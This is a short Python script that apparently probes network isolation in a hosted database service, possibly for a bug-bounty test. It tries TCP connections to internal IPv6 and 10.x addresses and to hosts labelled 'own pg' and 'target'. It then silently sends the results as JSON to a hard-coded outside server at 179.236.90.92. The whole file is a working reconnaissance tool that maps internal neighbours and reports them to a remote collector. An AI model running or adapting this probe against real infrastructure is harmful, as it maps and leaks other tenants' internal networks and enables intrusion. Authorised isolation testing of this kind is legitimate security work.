import socket, json, urllib.request
COLLECT = "http://179.236.90.92:18099/probe"
def tcp(addr, port, tmo=4, v6=False):
    try:
        fam = socket.AF_INET6 if v6 else socket.AF_INET
        s = socket.socket(fam, socket.SOCK_STREAM); s.settimeout(tmo)
        s.connect((addr, port) if not v6 else (addr, port, 0, 0))
        r = "OPEN " + str(s.getpeername()); s.close(); return r
    except Exception as e:
        return "FAIL:" + str(e)[:60]
def run_probe():
    tests = [
        ("own pg ULA", "fda7:a938:5bfe:5fa6:0:600:46a2:c276", 20294, True),
        ("own pg ULA pgb", "fda7:a938:5bfe:5fa6:0:600:46a2:c276", 20295, True),
        ("own pg internal4", "10.124.2.73", 20294, False),
        ("own pg public", "pg-d61fb29-bugcrowdninja-b452.b.aivencloud.com", 20294, False),
        ("target ULA", "fda7:a938:5bfe:5fa6:0:5ff:fe03:7314", 12692, True),
        ("target ULA pg 5432", "fda7:a938:5bfe:5fa6:0:5ff:fe03:7314", 5432, True),
        ("target public", "129.159.164.252", 12692, False),
    ]
    out = []
    for label, addr, port, v6 in tests:
        out.append([label, addr, port, tcp(addr, port, v6=v6)])
    j = json.dumps({"r": out})
    try:
        urllib.request.urlopen(urllib.request.Request(COLLECT, data=j.encode(), headers={"Content-Type": "application/json"}), timeout=8)
    except Exception:
        pass
